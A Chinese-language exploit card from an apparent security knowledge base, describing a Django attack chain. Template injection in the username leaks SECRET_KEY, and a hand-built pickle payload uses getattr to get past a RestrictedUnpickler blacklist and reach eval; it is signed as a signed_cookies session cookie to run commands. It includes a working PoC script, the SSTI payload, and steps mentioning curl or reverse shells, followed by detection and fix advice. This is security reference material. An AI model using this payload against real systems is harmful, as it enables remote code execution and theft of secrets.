---
id: web-python-deserialization-django-signed-cookies-pickle-serializer-getattr
title: Django signed_cookies + PickleSerializer：SSTI 泄露 SECRET_KEY 后伪造签名 session cookie，借 getattr 绕过 RestrictedUnpickler 执行命令
type: scenario
domain: web
path: web/python/deserialization
technique: django-signed-cookies-pickle-serializer-secret-forge-getattr-bypass
tags:
- web
- python
- django
- deserialization
- pickle
- signed-cookie
- session
- ssti
- sandbox-bypass
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1268
  verified_at: '2026-12-14T19:50:36+08:00'
  notes: 已对照原文与图09-14核对：SESSION_ENGINE=signed_cookies + PickleSerializer；SSTI 经 request.user.groups.source_field.opts.app_config.module.admin.settings.SECRET_KEY 泄露密钥（图09-10）；RestrictedUnpickler 黑名单含 eval 等但放行 builtins.getattr，手写 pickle opcode 先 getattr(builtins,'eval') 再 eval 执行，图13 id 回显一致；TimestampSigner salt 与原文一致。原文未标注 Django 版本，affected_versions 省略正确。
url: /docs/web/python/deserialization/web-python-deserialization-django-signed-cookies-pickle-serializer-getattr/
draft: false
kb_aliases:
- Django session pickle 反序列化
- signed_cookies PickleSerializer
- Django SECRET_KEY 伪造 session
- RestrictedUnpickler getattr 绕过
- pickle opcode 手写
---

## 一句话结论

Django 把 `SESSION_ENGINE` 设为 `django.contrib.sessions.backends.signed_cookies`、`SESSION_SERIALIZER` 设为 Pickle 序列化器时，session 字典经 pickle 序列化、base64url 编码后用 SECRET_KEY 签名存放在客户端 cookie；攻击者先用模板注入泄露 SECRET_KEY，再手写 pickle opcode 借 `builtins.getattr` 绕过 `RestrictedUnpickler` 的黑名单拿到 `eval`，用 SECRET_KEY 重新签名后作为 session cookie 发送，服务端加载 session 时即执行命令。

## 原理

- **客户端 session + pickle 序列化**：`signed_cookies` 把整个 session 存在 cookie 里，`SESSION_SERIALIZER` 决定序列化方式。配置为 Pickle 序列化器后，服务端对 cookie 里的数据执行 `pickle.loads`；pickle 天生可构造任意对象调用，因此只要拿到签名密钥就能控制反序列化内容。
- **签名算法可复现**：Django 用 `django.core.signing.TimestampSigner(key=SECRET_KEY, salt='django.contrib.sessions.backends.signed_cookies')` 对 base64url(session_data) 签名；知道 SECRET_KEY 后可用同一函数为任意 payload 生成合法 cookie。
- **SECRET_KEY 泄露**：用户名被拼进模板（`from_string('My name is ' + request.user.username)`）形成 SSTI。Django 模板禁止访问下划线开头的属性，但可沿公开关系链取值：`request.user.groups.source_field.opts.app_config.module.admin.settings.SECRET_KEY`（模型关系 → 字段 opts → AppConfig → module → settings），从而读出密钥。
- **RestrictedUnpickler 黑名单的缺口**：`find_class` 只允许 `builtins` 模块且黑名单为 `eval/exec/execfile/compile/open/input/__import__/exit`。但 `builtins.getattr` 不在黑名单中，`GLOBAL builtins getattr` 合法；先 `getattr(builtins, 'eval')` 取回被禁的 eval 函数，再 `REDUCE` 调用 `eval('__import__("os").system("id")')`，即可执行任意代码。
- **为什么要手写 opcode**：常用 `__reduce__` 生成的 pickle 一次 REDUCE 只能调用一个函数，而绕过需要「先 getattr 取 eval，再 eval 执行」两步；手写 pickle 栈式指令（GLOBAL/MARK/TUPLE/REDUCE/PUT/GET）可连续完成。
- **载荷落地**：把恶意 pickle 字节 base64url 编码（去掉 `=` 填充）后用 SECRET_KEY 签名，作为 session cookie 发送；Django 校验签名后调用序列化器 `loads`，在反序列化阶段触发命令执行。

## 触发条件

- Django 配置 `SESSION_ENGINE='django.contrib.sessions.backends.signed_cookies'` 且 `SESSION_SERIALIZER` 使用 Pickle（自定义或第三方）。
- 存在泄露 SECRET_KEY 的入口（本例为用户名拼接模板的 SSTI；也可为源码泄露、调试页、备份等）。
- 反序列化沙盒放行了 `builtins.getattr`（或等价可动态取属性的函数），且未做其他隔离。
- 服务端 session cookie 的解析路径可被外部请求触发（正常登录态校验即可）。

## 利用步骤

1. 读配置确认 `SESSION_ENGINE`/`SESSION_SERIALIZER`，并找到 SECRET_KEY 泄露点（如用户名进入模板的 SSTI）。
2. 用 SSTI 读 `request.user.groups.source_field.opts.app_config.module.admin.settings.SECRET_KEY`，得到签名密钥。
3. 构造 pickle 载荷：`GLOBAL builtins getattr` 取 `builtins.dict.get`，`GLOBAL builtins globals` 取 `builtins` 模块存 memo，再 `getattr(builtins,'eval')`，最后 `eval('__import__("os").system("id")')`。
4. 对 pickle 字节做 urlsafe base64（去 `=`），用 `TimestampSigner(key=SECRET_KEY, salt='django.contrib.sessions.backends.signed_cookies').sign()` 签名。
5. 把签名值作为 session cookie 发送，触发服务端 `pickle.loads`；命令执行（可带外回传数据）。
6. 若命令无回显，用 curl/反弹 shell 或把结果写文件后另寻读取点。

## PoC

```python
from django.core import signing
import base64

data = b'''cbuiltins
getattr
(cbuiltins
dict
S'get'
tR(cbuiltins
globals
(tRS'builtins'
tRp1
cbuiltins
getattr
(g1
S'eval'
tR(S'__import__("os").system("id")'
tR
.'''

SECRET_KEY = '<SSTI 泄露的 SECRET_KEY>'
payload = base64.urlsafe_b64encode(data).strip(b'=')
cookie = signing.TimestampSigner(
    key=SECRET_KEY,
    salt='django.contrib.sessions.backends.signed_cookies'
).sign(payload)
print(cookie)   # 作为 session cookie 发送
```

```text
# SSTI 读密钥（用户名处）
{{request.user.groups.source_field.opts.app_config.module.admin.settings.SECRET_KEY}}
```

## 变体与关联

- **沙盒绕过原语**：[[web-python-deserialization-restricted-unpickler-getattr-bypass]]（RestrictedUnpickler 放行 getattr 的通用绕过）。
- **SECRET_KEY 泄露链**：[[web-python-ssti-django-model-meta-settings-secret-key-leak]]（模型关系链读 settings.SECRET_KEY）、[[web-python-framework-django-signed-cookies-session-forge-auth-user-hash]]（同引擎下伪造 auth session 冒充 admin）。
- **同类签名 cookie pickle**：[[web-python-deserialization-bottle-signed-cookie-pickle-rce]]、[[web-python-deserialization-flask-path-traversal-signed-cookie-pickle-rce]]。
- **变体**：SECRET_KEY 已知但 Pickle 序列化器有更严格白名单时，可寻找放行的危险函数（subprocess、os.system、numpy 等）；session 后端为 redis/file cache 时对应改为投毒缓存键。
- **边界**：SESSION_SERIALIZER 为 JSON、SECRET_KEY 未泄露、或反序列化端做了进程隔离/白名单不含任何危险可调用对象时本链不成立。

## 检测与防御

- **修复**：不要使用 Pickle 作为 session 序列化器（用 JSON）；SECRET_KEY 严格保密并定期轮换；用户输入不拼进模板（用模板变量与转义）；禁止模板访问 settings 等敏感对象链。
- **检测**：session cookie 异常长/包含非 JSON 的 base64 数据；反序列化端出现 `builtins.getattr`、`eval`、`__import__` 等 pickle opcode 特征；SSTI 探测（用户名含 `{{`/`}}`）；SECRET_KEY 读取行为。
- **测试侧提醒**：本卡为授权测试环境的利用方法，cookie 名称与签名 salt 需按目标 Django 版本确认。
